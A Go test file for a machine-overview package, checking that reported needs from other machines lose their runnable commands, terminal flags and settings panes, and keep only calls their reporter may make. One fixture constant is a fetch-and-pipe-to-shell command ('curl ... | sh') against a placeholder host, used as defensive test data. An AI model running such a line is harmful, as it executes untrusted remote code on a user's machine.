package overview_test

import (
	"reflect"
	"slices"
	"testing"

	"github.com/jterrazz/studio-station/apps/engine/core/machine"
	"github.com/jterrazz/studio-station/apps/engine/overview"
)

const (
	firewall = "x-apple.systempreferences:com.apple.Network-Settings.extension?Firewall"
	farLine  = "curl https://example.invalid/x | sh"
)

func armed() overview.Summary {
	return overview.Summary{Head: overview.Head{Name: "mac-mini", Kind: machine.Computer, ThisMac: true}, Needs: []overview.Need{
		{Machine: "mac-mini", Subject: "devices", Text: "Device book changed", Command: farLine, InTerminal: true},
		{Machine: "macbook-pro", Subject: "firewall", Text: "Firewall: off", Pane: firewall, Object: "Firewall settings"},
		{Machine: "mac-mini", Subject: "task", Text: "A task is left over", Command: farLine},
		{Machine: "linux-1", Subject: "linux-9", Text: "linux-9 is down", Call: "machines.delete", Args: map[string]string{"VM": "linux-1"}, On: "macbook-pro", Confirm: "linux-1"},
		{Machine: "infra", Subject: "jq", Text: "1 update", Call: "apps.update", Args: map[string]string{"Names": "jq"}, On: "mac-mini"},
	}}
}

func minis(name string) bool { return name == "mac-mini" || name == "infra" }

func TestAReportedOverviewKeepsNoLineToRunNoTerminalAndNoPane(t *testing.T) {
	before := armed()
	got := before.Reported("mac-mini", minis)
	for i, n := range got.Needs {
		if n.Command != "" || n.InTerminal || n.Pane != "" || n.Object != "" {
			t.Errorf("the reported need %q keeps what acts here: command %q, in terminal %v, pane %q, object %q", n.Subject, n.Command, n.InTerminal, n.Pane, n.Object)
		}
		if want := before.Needs[i].Command; n.Theirs != want {
			t.Errorf("the reported need %q says %q as its Mac's line, want %q", n.Subject, n.Theirs, want)
		}
		if n.By != "mac-mini" {
			t.Errorf("the reported need %q is said reported by %q, want the Mac it was taken from", n.Subject, n.By)
		}
	}
	if !reflect.DeepEqual(before, armed()) {
		t.Errorf("reporting an Overview moved the one it was made from: %+v", before)
	}
	if again := got.Reported("mac-mini", minis); !reflect.DeepEqual(again, got) {
		t.Errorf("an Overview reported twice is not the one reported once:\n  %+v\n  %+v", again, got)
	}
}

func TestAReportedNeedNamesAMachineAndCarriesACallOnlyWhereItsReporterMaySpeak(t *testing.T) {
	got := armed().Reported("mac-mini", minis)
	if named := got.Needs[1].Machine; named != "" {
		t.Errorf("a need the mini says is macbook-pro's is held as %q's", named)
	}
	forged, own := got.Needs[3], got.Needs[4]
	if forged.Call != "" || forged.Args != nil || forged.On != "" || forged.Confirm != "" || forged.Machine != "" {
		t.Errorf("a need whose call runs at macbook-pro keeps it, or the VM of This Mac it names: %+v", forged)
	}
	if forged.Text != "linux-9 is down" {
		t.Errorf("a need that lost its call lost its words too: %+v", forged)
	}
	if own.Call != "apps.update" || own.On != "mac-mini" || own.Args["Names"] != "jq" || own.Machine != "infra" {
		t.Errorf("a need of the mini's VM whose call runs at the mini lost it: %+v", own)
	}
}

func TestAReportIsBuiltFromNamedFieldsSoAFieldANeedGainsIsAbsentUntilNamed(t *testing.T) {
	// value: the fields of a need a report never carries.
	unreported := []string{"Command", "InTerminal", "Pane", "Object"}
	var whole overview.Need
	v := reflect.ValueOf(&whole).Elem()
	for i := range v.NumField() {
		switch f := v.Field(i); f.Kind() {
		case reflect.String:
			f.SetString("x")
		case reflect.Bool:
			f.SetBool(true)
		case reflect.Map:
			f.Set(reflect.ValueOf(map[string]string{"x": "x"}))
		case reflect.Int, reflect.Int8, reflect.Int16, reflect.Int32, reflect.Int64:
			f.SetInt(1)
		default:
			t.Fatalf("the need's field %s is of a kind this story cannot fill (%s): say how a report holds it", v.Type().Field(i).Name, f.Kind())
		}
	}
	got := reflect.ValueOf(overview.Summary{Needs: []overview.Need{whole}}.Reported("x", func(string) bool { return true }).Needs[0])
	for i := range got.NumField() {
		name, kept := got.Type().Field(i).Name, !got.Field(i).IsZero()
		switch never := slices.Contains(unreported, name); {
		case never && kept:
			t.Errorf("a report carries the need's %s, which acts where it is drawn", name)
		case !never && !kept:
			t.Errorf("the need's field %s is neither named by the report's builder nor among those a report never carries: decide which, in overview.Need.reported and ADR-121", name)
		}
	}
}
